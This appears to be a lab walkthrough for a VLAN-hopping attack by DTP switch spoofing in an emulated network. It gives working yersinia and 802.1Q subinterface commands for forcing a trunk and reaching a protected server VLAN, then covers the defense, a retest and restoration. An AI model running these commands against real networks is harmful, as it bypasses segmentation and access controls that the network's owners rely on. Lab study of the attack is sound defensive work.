# VLAN hopping — switch spoofing (DTP) — attack commands

**Attack goal:** the attacker's port (Gi0/1) is in `dynamic auto`, that is, it accepts
**negotiating a trunk**. Kali impersonates a switch by sending **DTP** frames and gets
Gi0/1 to become a **trunk**. A trunk carries *all* VLANs → Kali is no longer confined to
VLAN 10 and reaches **VLAN 20** (servers), which the network policy **does not allow** it to
reach.

**Why the test is conclusive.** In the baseline, the gateway's ACL `POLITICA_VLAN10`
prevents Kali (`10.0.10.66`) from reaching VLAN 20 by **routing**: its `ping 10.0.20.11` fails. If
after the attack the ping responds, it can only be because Kali **hopped VLANs at layer 2**, without
passing through the gateway or the ACL.

**What must be demonstrated:** capturing a tagged frame is not enough. One must
prove **concrete access** (Kali receives a response from SRV20 in VLAN 20), repeat the test
after the defense, and document the port, trunk, and native VLAN configuration that makes the
scenario possible.

> Tool: `yersinia` (DTP attack) + Linux 802.1Q subinterface. Guided walkthrough:
> `docs/2_reproducible_tutorial.md`, Part 9.

---

## Step 1 — Initial state (configuration that enables the scenario)

Document the vulnerable port and the absence of a trunk:
```
SW1# show interfaces GigabitEthernet0/1 switchport
SW1# show interfaces trunk           ! empty
```
Expected: `Administrative Mode: dynamic auto`, `Operational Mode: static access`,
`Administrative Trunking Encapsulation: dot1q`, `Negotiation of Trunking: On`,
`Trunking Native Mode VLAN: 1 (default)`. **That `dynamic auto` + DTP On is the vulnerability.**

Confirm that the **policy** prevents Kali from reaching VLAN 20 by the normal path:
```bash
kali$ ping -c3 10.0.20.11            # should FAIL
```
```
SW1# show ip access-lists POLITICA_VLAN10   ! the 'deny' line counter went up with that ping
PC1> ping 10.0.20.11                        ! OK: PC1 is authorized
```
Save as "before".

## Step 2 — Running the attack (on Kali)

Launch the DTP "enabling trunking" attack:
```bash
sudo yersinia dtp -attack 1 -interface eth0
```
(interactive alternative: `sudo yersinia -I` → `g` → choose DTP → `x` → *enabling trunking*.)

This sends DTP *desirable* frames to SW1. Gi0/1, which was in `dynamic auto`, accepts and **forms the
trunk** (it may take a few seconds). Verify on the switch:
```
SW1# show interfaces trunk           ! Gi0/1 now appears: Mode auto, Encapsulation 802.1q,
                                     ! Status trunking, Native vlan 1, allowed VLANs 1-4094
SW1# show interfaces GigabitEthernet0/1 switchport   ! Operational Mode: trunk
```

> Side effect: the trunk's **native** VLAN is 1. From now on Kali's **untagged**
> traffic (`eth0`, `10.0.10.66`) falls into VLAN 1, not VLAN 10. This is expected.

## Step 3 — Observable effect: concrete access to VLAN 20

With the trunk up, Kali creates a **tagged subinterface** for VLAN 20 and gives itself an IP in
that subnet:
```bash
sudo modprobe 8021q
sudo ip link add link eth0 name eth0.20 type vlan id 20
sudo ip addr add 10.0.20.66/24 dev eth0.20
sudo ip link set eth0.20 up

# THE TEST: reach the VLAN 20 server
ping -c5 10.0.20.11                  # now it RESPONDS -> concrete access to VLAN 20
```

Supporting evidence:
```
SW1# show mac address-table vlan 20     ! Kali's MAC learned on Gi0/1 inside VLAN 20
SW1# show ip access-lists POLITICA_VLAN10   ! the 'deny' counter does NOT rise: traffic did not go through the gateway
SRV20> show arp                          ! 10.0.20.66 with Kali's MAC
```
Capture: in GNS3, *Start capture* on the **SW1 Gi0/1 ↔ Kali** link before the ping; in Wireshark
(filter `icmp`) the packets show the **802.1Q, ID: 20** header. Save as
`evidence/vlan_hopping/vlanhop_access.pcapng`.

> **Why this does prove the hop (and a tagged capture does not):** the **answered** `ping`
> proves that Kali does not merely *see* VLAN 20 frames, but **interacts** with a host of that
> VLAN, and the ACL and MAC table prove it did so at layer 2, not through the router.

## Step 4 — Defense
See `defense.md` (`switchport mode access` + `switchport nonegotiate`).

## Step 5 — Repeat the same test with the defense active
With `yersinia` still sending DTP and `eth0.20` still configured on Kali:
- `show interfaces trunk` stays **empty**; Gi0/1 in `static access`, `Negotiation of Trunking: Off`.
- `ping -c5 10.0.20.11` from Kali **fails** (0 of 5).
- `show mac address-table vlan 20` no longer has Kali's MAC.
- Legitimate connectivity: `kali$ ping -c3 10.0.10.1` OK (Kali returns to VLAN 10) and
  `PC1> ping 10.0.20.11` OK.

## Step 6 — Restore
```bash
sudo killall yersinia
sudo ip link delete eth0.20
```
On the switch: `configure replace nvram:startup-config force` (Gi0/1 returns to `dynamic auto`).
Revalidate with `lab/baseline_check.md`.
